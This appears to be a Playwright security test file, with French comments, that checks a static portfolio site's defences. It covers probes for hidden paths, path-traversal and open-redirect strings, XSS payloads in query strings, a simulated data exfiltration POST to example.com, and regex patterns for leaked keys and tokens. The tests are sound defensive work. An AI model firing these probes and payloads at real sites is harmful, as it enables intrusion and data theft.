// Sécurité, sur le vrai serveur local : adresses cachées, méthodes, en-têtes, secrets,
// et ce que la page a le droit de faire dans le navigateur.
import { test, expect } from '@playwright/test';
import { readdir, readFile } from 'node:fs/promises';
import { join } from 'node:path';
import { attendre3d, sans3d } from './outils.js';

test('adresses cachées ou devinées : toutes en 404', async ({ request }) => {
  for (const chemin of ['/admin', '/admin/', '/wp-admin', '/wp-login.php', '/login', '/api', '/api/users', '/api/admin',
    '/.env', '/.dev.vars', '/.git/config', '/.gitignore', '/wrangler.jsonc', '/package.json', '/package-lock.json',
    '/README.md', '/SECURITY.md', '/src/front/main.js', '/tests/e2e/securite.spec.js', '/_headers', '/_redirects',
    '/../package.json', '/js/main.js.map', '/.DS_Store',
    // Aucun dossier ne se laisse lister.
    '/css/', '/js/', '/fonts/', '/tableaux/', '/.well-known/']) {
    const reponse = await request.get(chemin, { maxRedirects: 0 });
    expect(reponse.status(), chemin).toBe(404);
  }
});

// Sortir du dossier publié, se faire rediriger vers un autre site, faire planter le serveur :
// chaque adresse doit finir en 404, sans jamais quitter le site ni provoquer d'erreur 500.
test('adresses tordues : ni fichier hors du site, ni erreur du serveur', async ({ request, baseURL }) => {
  const tordues = ['/..%2f..%2fpackage.json', '/%2e%2e/package.json', '/..;/package.json',
    '//example.com', '/%2F%2Fexample.com', '/%5Cexample.com', '///example.com/index.html',
    '/%00', '/index.html%00.js', `/${'a'.repeat(9000)}`];
  for (const chemin of tordues) {
    let reponse = await request.get(baseURL + chemin, { maxRedirects: 0 });
    for (let saut = 0; saut < 3 && reponse.status() >= 300 && reponse.status() < 400; saut += 1) {
      // Une redirection doit rester sur le site : une adresse qui commence par un seul "/".
      const suite = reponse.headers().location;
      expect(suite, chemin).toMatch(/^\/(?![\/\\])/);
      reponse = await request.get(baseURL + suite, { maxRedirects: 0 });
    }
    expect(reponse.status(), chemin.slice(0, 40)).toBe(404);
    expect(await reponse.text()).not.toContain('"devDependencies"');
  }
});

test('un script glissé dans l’adresse n’est repris nulle part dans la page', async ({ request }) => {
  const reponse = await request.get('/?q=<script>alert(1)</script>&nom="><img src=x onerror=alert(1)>');
  expect(reponse.status()).toBe(200);
  const html = await reponse.text();
  expect(html).not.toContain('alert(1)');
  expect(html).not.toContain('onerror');
});

test('le site ne fait que répondre à des lectures : aucune écriture acceptée', async ({ request }) => {
  for (const chemin of ['/', '/admin', '/js/main.js']) {
    for (const method of ['POST', 'PUT', 'PATCH', 'DELETE']) {
      const reponse = await request.fetch(chemin, { method, data: 'role=admin' });
      expect([404, 405], `${method} ${chemin}`).toContain(reponse.status());
    }
    // TRACE renverrait la requête telle quelle, OPTIONS dirait à un autre site ce qu'il a le droit de faire.
    const trace = await request.fetch(chemin, { method: 'TRACE' });
    expect([404, 405], `TRACE ${chemin}`).toContain(trace.status());
    const options = await request.fetch(chemin, { method: 'OPTIONS', headers: { Origin: 'https://example.com', 'Access-Control-Request-Method': 'POST' } });
    expect(options.headers()['access-control-allow-origin'], `OPTIONS ${chemin}`).toBeUndefined();
    expect(options.headers()['access-control-allow-methods']).toBeUndefined();
  }
});

test('en-têtes de sécurité sur chaque réponse', async ({ request }) => {
  // Pages, fichiers, page 404 et redirection ("/index.html" renvoie vers "/").
  for (const chemin of ['/', '/css/style.css', '/js/main.js', '/fonts/archivo.woff2', '/tableaux/vinci-joconde.webp', '/favicon.svg', '/favicon.ico', '/page-inexistante', '/index.html']) {
    const h = (await request.get(chemin, { maxRedirects: 0 })).headers();
    const csp = h['content-security-policy'];
    expect(csp, chemin).toContain("default-src 'none'");
    expect(csp).toContain("script-src 'self';");
    expect(csp).toContain("style-src 'self';");
    // Les peintures viennent du site lui-même : aucune image d'un autre site n'est admise.
    expect(csp).toContain("img-src 'self';");
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("require-trusted-types-for 'script'");
    expect(csp).not.toContain('unsafe');
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['x-frame-options']).toBe('DENY');
    expect(h['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(h['permissions-policy']).toContain('camera=()');
    expect(h['strict-transport-security']).toContain('max-age=');
    expect(h['access-control-allow-origin']).toBeUndefined();
  }
});

test('le HTML ne contient ni script ni style écrit dans la page', async ({ request }) => {
  for (const chemin of ['/', '/page-inexistante']) {
    const html = await (await request.get(chemin)).text();
    expect(html, chemin).not.toMatch(/<script(?![^>]*\ssrc=)/i);
    expect(html).not.toMatch(/<style/i);
    expect(html).not.toMatch(/\sstyle=/i);
    expect(html).not.toMatch(/\son[a-z]+=/i);
    expect(html).not.toMatch(/javascript:/i);
  }
});

test('la page ne contacte aucun autre site et ne dépose rien dans le navigateur', async ({ page, context, baseURL }) => {
  const ailleurs = [];
  const appels = [];
  page.on('request', (requete) => {
    if (!requete.url().startsWith(baseURL)) ailleurs.push(requete.url());
    if (['fetch', 'xhr', 'websocket', 'eventsource'].includes(requete.resourceType())) appels.push(requete.url());
  });
  await page.goto('/');
  await attendre3d(page);
  await page.evaluate(() => window.scrollTo(0, document.documentElement.scrollHeight));
  await page.waitForTimeout(300);
  expect(ailleurs).toEqual([]);
  expect(appels).toEqual([]);
  expect(await context.cookies()).toEqual([]);
  expect(await page.evaluate(() => localStorage.length + sessionStorage.length)).toBe(0);
});

test('aucun formulaire, aucun champ de saisie, aucun cadre', async ({ page }) => {
  await sans3d(page);
  await page.goto('/');
  await expect(page.locator('form, input, textarea, select, iframe, object, embed')).toHaveCount(0);
});

test('Trusted Types : le navigateur refuse le HTML injecté par innerHTML', async ({ page }) => {
  await sans3d(page);
  await page.goto('/');
  const resultat = await page.evaluate(() => {
    try {
      document.createElement('div').innerHTML = '<img src=x onerror="document.body.dataset.pirate=1">';
      return 'accepté';
    } catch (erreur) {
      return erreur.name;
    }
  });
  expect(resultat).toBe('TypeError');
});

test('un script ajouté après coup ne s’exécute pas, un envoi vers un autre site échoue', async ({ page }) => {
  await sans3d(page);
  await page.goto('/');
  const resultat = await page.evaluate(async () => {
    // Un script écrit dans la page. Trusted Types refuse déjà de le remplir ; sans cela,
    // la CSP refuserait de l'exécuter. Dans les deux cas, "window.pirate" ne doit pas exister.
    try {
      const script = document.createElement('script');
      script.textContent = 'window.pirate = 1';
      document.body.append(script);
    } catch { /* refusé par Trusted Types */ }
    // Un envoi de données vers un autre site : la CSP (connect-src 'none') doit le bloquer.
    let envoi = 'parti';
    try {
      await fetch('https://example.com/vol', { method: 'POST', body: document.title });
    } catch {
      envoi = 'bloqué';
    }
    return { pirate: window.pirate ?? null, envoi };
  });
  expect(resultat).toEqual({ pirate: null, envoi: 'bloqué' });
});

test('aucun fichier servi ne contient de clé, de jeton ou de mot de passe', async () => {
  const MOTIFS = [
    /eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/,                                   // jeton JWT
    /\b(?:sk|pk|ghp|gho|github_pat|xox[abp])[-_][A-Za-z0-9_-]{16,}/,                // clés à préfixe connu
    /\bAKIA[0-9A-Z]{16}\b/,                                                        // clé AWS
    /-----BEGIN [A-Z ]*PRIVATE KEY-----/,
    /(?:api[_-]?key|secret|password|passwd|bearer)["']?\s*[:=]\s*["'][A-Za-z0-9+/_-]{16,}["']/i,
  ];
  const fichiers = (await lister('public')).filter((f) => /\.(html|css|js|svg|txt|json)$/.test(f) || f.endsWith('_headers'));
  expect(fichiers.length).toBeGreaterThan(5);
  for (const fichier of fichiers) {
    const contenu = await readFile(fichier, 'utf8');
    for (const motif of MOTIFS) expect(motif.test(contenu), `${fichier} : ${motif}`).toBe(false);
  }
});

test('security.txt indique où signaler une faille, et n’est pas périmé', async ({ request }) => {
  const reponse = await request.get('/.well-known/security.txt');
  expect(reponse.status()).toBe(200);
  const texte = await reponse.text();
  expect(texte).toMatch(/^Contact: https:\/\/github\.com\/WesleyZhv\/portfolio\/security\/advisories\/new$/m);
  const expire = new Date(/^Expires: (.+)$/m.exec(texte)[1]);
  expect(expire.getTime()).toBeGreaterThan(Date.now());
});

async function lister(dossier) {
  const entrees = await readdir(dossier, { withFileTypes: true, recursive: true });
  return entrees.filter((e) => e.isFile()).map((e) => join(e.parentPath ?? e.path, e.name));
}
